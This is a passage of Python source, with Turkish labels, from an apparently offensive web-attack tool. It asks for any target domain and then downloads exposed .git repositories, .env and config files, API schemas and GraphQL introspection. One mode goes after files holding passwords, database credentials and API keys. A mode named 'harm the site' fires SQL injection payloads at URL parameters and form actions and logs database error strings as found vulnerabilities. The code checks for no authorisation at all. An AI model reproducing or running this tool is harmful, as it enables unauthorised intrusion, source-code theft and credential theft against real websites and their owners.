                self._log("KOD", f"  .git: {gp} ({len(r.content)} byte)")

        # Pack dosyalarını çek
        packs_r = self.htt.get("/.git/objects/info/packs")
        if packs_r and packs_r.status_code == 200:
            # V203-FIX-6: Doğru pack URL formatı
            for pack_hash in re.findall(r"([a-f0-9]{40})", packs_r.text):
                pack_url = f"/.git/objects/pack/pack-{pack_hash}.pack"
                idx_url  = f"/.git/objects/pack/pack-{pack_hash}.idx"
                for pu in (pack_url, idx_url):
                    rp = self.htt.get(pu, timeout=CFG.TIMEOUT_HTTP_BUYUK)
                    if rp and rp.status_code == 200 and len(rp.content) > 100:
                        fn = os.path.basename(pu)
                        fp = os.path.join(git_dir, fn)
                        with open(fp, "wb") as f:
                            f.write(rp.content)
                        self._log("KOD", f"  pack: {fn} ({len(rp.content)/1024:.1f} KB)")

    def html_varliklari_cek(self):
        """V203-FIX-3: HTML sayfasından SADECE kaynak kod dosyaları çek."""
        r = self.htt.get(self.parsed.path or "/")
        if not r or r.status_code != 200:
            return
        html = r.text
        self._log("KOD", "HTML varlıkları çekiliyor (kaynak kod odaklı)...")

        assets = set()
        for m in re.finditer(r"""(?:src|href)=["']([^"']+)["']""", html):
            assets.add(m.group(1))
        for m in re.finditer(r"""["'](/[^"']*\.(?:css|js|json|xml|map))['""]""", html):
            assets.add(m.group(1))

        # V1.600.0: Genişletilmiş kaynak kod uzantıları
        KAYNAK_UZANTILAR = r"\.(css|js|jsx|ts|tsx|vue|svelte|json|xml|php|py|rb|go|rs|java|cs|map|conf|yml|yaml|sh|tf|toml|env|graphql|prisma|sql|ini|cfg|properties|gradle|lock)$"

        indirildi = 0
        for a in list(assets)[:80]:
            if a.startswith("//") or (a.startswith("http") and self.host not in a):
                continue
            if a.startswith("http"):
                yol = urllib.parse.urlparse(a).path
            else:
                yol = a if a.startswith("/") else "/" + a

            if not re.search(KAYNAK_UZANTILAR, yol, re.I):
                continue

            gecerli, r2, neden = self._indir_ve_dogrula(yol)
            if gecerli and r2:
                ct = r2.headers.get("Content-Type", "")
                self._kaydet(yol, r2.content, ct)
                self.bulunan[yol] = len(r2.content)
                indirildi += 1
                if indirildi >= 25:
                    break

        self._log("KOD", f"HTML varlıkları: {indirildi} dosya indirildi")

    def api_kesfet(self):
        """V203-FIX-7: GraphQL introspect POST ile gönderildi."""
        api_yollari = [
            "/swagger.json", "/swagger.yaml", "/openapi.json",
            "/api/swagger.json", "/api/v1/swagger.json",
            "/api/v2/swagger.json", "/api/docs",
        ]
        for yol in api_yollari:
            gecerli, r, neden = self._indir_ve_dogrula(yol)
            if gecerli and r:
                ct = r.headers.get("Content-Type", "")
                self._kaydet(yol, r.content, ct)
                self.bulunan[yol] = len(r.content)
                self._log("KOD", f"API doc: {yol} ({len(r.content)} byte)")

        # V203-FIX-7: GraphQL introspect — POST zorunlu
        gql_url = "/graphql"
        gql_introspect_query = {
            "query": "{ __schema { types { name } } }"
        }
        try:
            gql_r = self.htt.s.post(
                self.base + gql_url,
                json=gql_introspect_query,
                headers={"Content-Type": "application/json"},
                timeout=CFG.TIMEOUT_HTTP
            )
            if gql_r and gql_r.status_code == 200 and len(gql_r.content) > 50:
                try:
                    import json as _j
                    gql_data = _j.loads(gql_r.content)
                    if "data" in gql_data or "errors" in gql_data:
                        self._kaydet("/graphql_introspect", gql_r.content, "application/json")
                        self.bulunan["/graphql_introspect"] = len(gql_r.content)
                        self._log("KOD", f"GraphQL schema: {len(gql_r.content)} byte")
                except Exception:
                    pass
        except Exception as e:
            self._log("KOD", f"GraphQL POST hatası: {e}")

    # ── MOD 1: SADECE KAYNAK KOD ──────────────────────────────────
    def sadece_kaynak_cek(self):
        self._log("KOD", f"Kaynak kod tarama: {len(KAYNAK_YOLLARI_GENISLETILMIS)} yol (V203)")
        for yol in KAYNAK_YOLLARI_GENISLETILMIS:
            gecerli, r, neden = self._indir_ve_dogrula(yol)
            if gecerli and r:
                ct = r.headers.get("Content-Type", "")
                self._kaydet(yol, r.content, ct)
                self.bulunan[yol] = len(r.content)
                self._log("KOD", f"  BULUNDU: {yol} ({len(r.content)} byte)")
                if yol in ("/.git/config", "/.git/HEAD"):
                    self.git_derin_cek()
        self.html_varliklari_cek()
        self.api_kesfet()
        self._rapor_yaz()
        return {"bulunan": self.bulunan, "indirilen": self.indirilen, "hatali": self.hatali}

    # ── MOD 2: TÜM DOSYALAR ───────────────────────────────────────
    def tum_dosyalar_cek(self):
        hedefler = TUM_DOSYALAR_YOLLARI
        self._log("KOD", f"Tüm dosya tarama: {len(hedefler)} yol (doğrulamasız, V203)")
        for yol in hedefler:
            gecerli, r, neden = self._indir_dogrulamasiz(yol)
            if gecerli and r:
                ct = r.headers.get("Content-Type", "")
                self._kaydet(yol, r.content, ct)
                self.bulunan[yol] = len(r.content)
                self._log("KOD", f"  İNDİRİLDİ: {yol} ({len(r.content)} byte)")
        self.html_varliklari_cek()
        self.api_kesfet()
        self._rapor_yaz()
        return {"bulunan": self.bulunan, "indirilen": self.indirilen}

    # ── MOD 3: SADECE VERİ ÇEK ────────────────────────────────────
    def sadece_veri_cek(self):
        self._log("KOD", f"Veri çekme taraması: {len(VERI_CEKME_YOLLARI)} kritik yol (V203)")
        for yol in VERI_CEKME_YOLLARI:
            gecerli, r, neden = self._indir_ve_dogrula(yol)
            if gecerli and r:
                ct = r.headers.get("Content-Type", "")
                self._kaydet(yol, r.content, ct)
                self.bulunan[yol] = len(r.content)
                onizleme = r.content[:300].decode("utf-8", errors="ignore")
                self._log("ŞİF", f"  VERİ: {yol} — {onizleme[:80]}...")
        self._rapor_yaz()
        return {"bulunan": self.bulunan, "indirilen": self.indirilen, "hatali": self.hatali}

    # ── MOD 4: ZARAR VER ──────────────────────────────────────────
    def zarar_ver(self, console_obj=None):
        """V203-FIX-9: Form fuzzing gerçekten çalışıyor + genişletilmiş payloads."""
        sonuclar = []
        self._log("ENJ", "Zarar verme modu başlıyor (V203)...")

        formlar = []
        input_adlari = []
        form_actions = []

        try:
            r0 = self.htt.get("/")
            if r0 and r0.status_code == 200:
                # V203-FIX-9: Form action URL'lerini de topla
                for m in re.finditer(r'<form[^>]*action=["\']?([^"\'>]+)', r0.text, re.I):
                    form_actions.append(m.group(1))
                formlar = form_actions
                input_adlari = re.findall(r'<input[^>]*name=["\']([^"\']+)', r0.text, re.I)
                self._log("ENJ", f"  {len(formlar)} form, {len(input_adlari)} input bulundu")
        except Exception:
            pass

        # Ana sayfa GET param testi
        test_yollari = ["/?id=", "/?q=", "/?page=", "/?cat=", "/?search="]
        # V203-FIX-9: Form action'larından ek yollar
        for action in form_actions[:5]:
            if action.startswith("/"):
                for inp in (input_adlari[:3] if input_adlari else ["id"]):
                    test_yollari.append(f"{action}?{inp}=")

        for payload in ZARAR_SQL_PAYLOADS:
            for yol_prefix in test_yollari:
                test_url = f"{yol_prefix}{urllib.parse.quote(payload)}"
                try:
                    r = self.htt.get(test_url)
                    if r and r.status_code == 200:
                        icerik = r.text.lower()
                        zafiyet_isaretleri = [
                            "sql syntax", "mysql_fetch", "warning: mysql",
                            "you have an error", "unclosed quotation",
                            "unterminated string", "sqlite_", "ora-01",
                            "pg_query", "sqlstate",
                            "mariadb", "syntax error",
                        ]
                        for iz in zafiyet_isaretleri:
                            if iz in icerik:
                                kayit = {
                                    "url": test_url,
                                    "payload": payload,
                                    "iz": iz,
                                    "durum": "ZAFİYET BULUNDU"
                                }
                                sonuclar.append(kayit)
                                self._log("ENJ", f"  ZAFİYET: {iz} — {payload[:40]}")
                                break
                except Exception:
                    pass
                time.sleep(0.2)

        rapor = os.path.join(self.out_dir, "zarar_ver_raporu.txt")
        with open(rapor, "w", encoding="utf-8") as f:
            f.write(f"V203 Zarar Ver Raporu — {self.host}\n")
            f.write(f"Tarih: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("=" * 60 + "\n\n")
            if sonuclar:
                f.write(f"ZAFİYET BULUNDU ({len(sonuclar)} adet):\n")
                for s in sonuclar:
                    f.write(f"  URL   : {s['url']}\n")
                    f.write(f"  Payload: {s['payload']}\n")
                    f.write(f"  İz    : {s['iz']}\n\n")
            else:
                f.write("Zafiyet bulunamadı.\n")

        return {"sonuclar": sonuclar, "rapor": rapor}

    # ── MOD 5: TAM TARAMA ─────────────────────────────────────────
    def tam_tarama(self, ekstra_yollar=None):
        hedefler = list(KAYNAK_YOLLARI_GENISLETILMIS)
        if ekstra_yollar:
            hedefler.extend(ekstra_yollar)

        self._log("KOD", f"Detaylı tarama: {len(hedefler)} yol (V203)")
        for yol in hedefler:
            gecerli, r, neden = self._indir_ve_dogrula(yol)
            if gecerli and r:
                ct = r.headers.get("Content-Type", "")
                self._kaydet(yol, r.content, ct)
                self.bulunan[yol] = len(r.content)
                self._log("KOD", f"  BULUNDU: {yol} ({len(r.content)} byte) [{neden}]")
                if yol in ("/.git/config", "/.git/HEAD"):
                    self.git_derin_cek()

        self.html_varliklari_cek()
        self.api_kesfet()
        self._rapor_yaz()
        return {"bulunan": self.bulunan, "indirilen": self.indirilen, "hatali": self.hatali}

    def _rapor_yaz(self):
        rapor_fp = os.path.join(self.out_dir, "detay_kaynak_raporu.txt")
        with open(rapor_fp, "w", encoding="utf-8") as f:
            f.write(f"V203 Detaylı Kaynak Kod Raporu — {self.host}\n")
            f.write(f"Tarih: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("=" * 60 + "\n\n")
            f.write(f"BULUNAN ({len(self.bulunan)} dosya):\n")
            for yol, boyut in self.bulunan.items():
                f.write(f"  ✔ {yol} ({boyut} byte)\n")
            f.write(f"\nENGELLENEN YANLIŞ VERİ ({len(self.hatali)} adet):\n")
            for yol, neden in self.hatali:
                f.write(f"  ✘ {yol} — {neden}\n")
        core.log(f"Detay raporu: {rapor_fp}", core.G)


# ════════════════════════════════════════════════════════════════════
# V203 — 5 SEÇENEKLİ MENÜ
# ════════════════════════════════════════════════════════════════════

def detayli_kaynak_menu(console, parsed=None, out_dir=None, durum=None):
    """V203: 5 modlu gelişmiş kaynak/veri/saldırı menüsü."""
    from rich.panel import Panel
    from rich.table import Table
    from rich import box

    if not parsed:
        import core as _core
        hedef = console.input(
            "\n[bold #ff1744]Hedef domain[/] [bold #ffe600](örn: site.com): [/]"
        ).strip()
        if not hedef:
            console.print("[bold #ff1744]Domain boş.[/]")
            return
        try:
            parsed = _core.normalize(hedef)
        except ValueError as e:
            console.print(f"[bold #ff1744]Hata: {e}[/]")
            return
        host = parsed.netloc.split(":")[0]
        import re as _re, time as _time
        # V2.100.0-FIX: Windows yasak karakterleri (`:`, `?`, `*`) de temizlenir
        domain_safe = _re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", host).strip(" .")[:80] or "hedef"
        stamp = _time.strftime("%Y%m%d_%H%M%S")
        base_dir = os.path.dirname(os.path.abspath(__file__))
        out_root  = os.path.join(base_dir, "sonuclar")
        out_dir   = os.path.join(out_root, f"{domain_safe}_DETAY_{stamp}")
        os.makedirs(out_dir, exist_ok=True)

    console.clear()

    tablo = Table(box=box.SIMPLE, padding=(0, 2), show_header=False, border_style="bold #00e5ff")
    tablo.add_column("No",  style="bold #ffe600", width=4)
    tablo.add_column("Mod", style="bold #ffffff",  width=22)
    tablo.add_column("Açıklama", style="#c8c8c8")

    tablo.add_row("[1]", "Sadece Kaynak Kod",
                 "Kaynak kod dosyaları (.git, .env, config) — format doğrulamalı (V203)")
    tablo.add_row("[2]", "Tüm Dosyalar",
                 "Her dosyayı dene: medya, log, admin, DB araçları, CI/CD")
    tablo.add_row("[3]", "Sadece Veri Çek",
                 "Şifre / DB kimlik bilgileri / API key içeren kritik dosyalar")
    tablo.add_row("[4]", "Siteye Zarar Ver",
                 "SQL injection + form fuzzing (V203: form action desteği)")
    tablo.add_row("[5]", "Tam Tarama",
                 "Tüm modları birleştir: kaynak + git derin + HTML + API + GraphQL")
    tablo.add_row("[0]", "Geri", "Ana menüye dön")

    console.print(Panel(
        tablo,
        title="[bold #00e5ff]V203 — DETAYLI KAYNAK / VERİ / SALDIRI[/]",
        box=box.DOUBLE,
        border_style="bold #00e5ff",
        padding=(1, 2)
    ))

    secim = console.input("\n[bold #ff1744]→[/] Mod seç [bold #ffe600](1-5 veya 0)[/]: ").strip()
    if secim == "0":
        return

    if secim not in ("1", "2", "3", "4", "5"):
        console.print("[bold #ff1744]Geçersiz seçim.[/]")
        time.sleep(0.8)
        return

    cekici = DetayliKaynakCekici(parsed, out_dir, durum)

    if secim == "1":
        console.print("\n[bold #00ff41]◆ MOD 1 — Kaynak Kod taranıyor (V203)...[/]")
        sonuc = cekici.sadece_kaynak_cek()

    elif secim == "2":
        console.print("\n[bold #ffe600]◆ MOD 2 — Tüm Dosyalar taranıyor (doğrulamasız, V203)...[/]")
        sonuc = cekici.tum_dosyalar_cek()

    elif secim == "3":
        console.print("\n[bold #ff9100]◆ MOD 3 — Kritik Veri Çekiliyor (V203)...[/]")
        sonuc = cekici.sadece_veri_cek()
        if cekici.bulunan:
            console.print(f"\n[bold #ff1744]{'─'*52}[/]")
            console.print("[bold #ffe600]  VERİ ÖNİZLEME:[/]")
            for yol in list(cekici.bulunan.keys())[:5]:
                fp_list = [f for f in cekici.indirilen if yol.lstrip("/").replace("/","_") in f]
                if fp_list:
                    try:
                        with open(fp_list[0], "rb") as f:
                            ham = f.read(200)
                        if b'\x00' in ham or ham[:2] in (b'PK', b'\x1f\x8b', b'\x7fELF'):
                            console.print(f"  [bold #00e5ff]{yol}[/]")
                            console.print(f"  [#888888][binary — {len(ham)} byte][/]\n")
                        else:
                            on = ham.decode("utf-8", errors="replace")
                            console.print(f"  [bold #00e5ff]{yol}[/]")
                            console.print(f"  [#c8c8c8]{on[:120]}[/]\n")
                    except Exception:
                        pass

    elif secim == "4":
        console.print("\n[bold #ff1744]◆ MOD 4 — ZARAR VER modu (V203: form fuzzing)...[/]")
        console.print("[bold #ffe600]  SQL injection + form action payload testi...[/]")
        sonuc = cekici.zarar_ver(console)
        zafiyet_say = len(sonuc.get("sonuclar", []))
        if zafiyet_say > 0:
            console.print(f"\n[bold #ff1744]  {'='*48}[/]")
            console.print(f"  [bold #ffe600]⚠ {zafiyet_say} ZAFİYET BULUNDU:[/]")
            for s in sonuc["sonuclar"]:
                console.print(f"  [bold #00ff41]  ✔ {s['iz']}[/] — {s['payload'][:50]}")
        else:
            console.print("[bold #c8c8c8]  Zafiyet bulunamadı.[/]")
        console.print(f"\n  [bold #ffe600]Rapor: {sonuc['rapor']}[/]")
        console.input("\n[bold #ffe600]Devam için Enter...[/]")
        return

    elif secim == "5":
        console.print("\n[bold #00e5ff]◆ MOD 5 — TAM TARAMA (V203)...[/]")
        sonuc = cekici.tam_tarama()

    # ── Özet ──
    console.print(f"\n[bold #ffe600]{'─'*52}[/]")
    console.print(f"  [bold #00ff41]Bulunan dosya   : {len(cekici.bulunan)}[/]")
    console.print(f"  [bold #ff1744]Engellenen yanlış: {len(cekici.hatali)}[/]")
    console.print(f"  [bold #c8c8c8]İndirilen       : {len(cekici.indirilen)} dosya[/]")

    if cekici.bulunan:
        console.print(f"\n  [bold #ffe600]Bulunan (ilk 10):[/]")
        for yol, boyut in list(cekici.bulunan.items())[:10]:
            console.print(f"  [bold #00e5ff]✔ {yol}[/] ({boyut} byte)")

    console.print(f"\n  [bold #ffe600]Çıktı: {out_dir}[/]")
    console.input("\n[bold #ffe600]Devam için Enter...[/]")
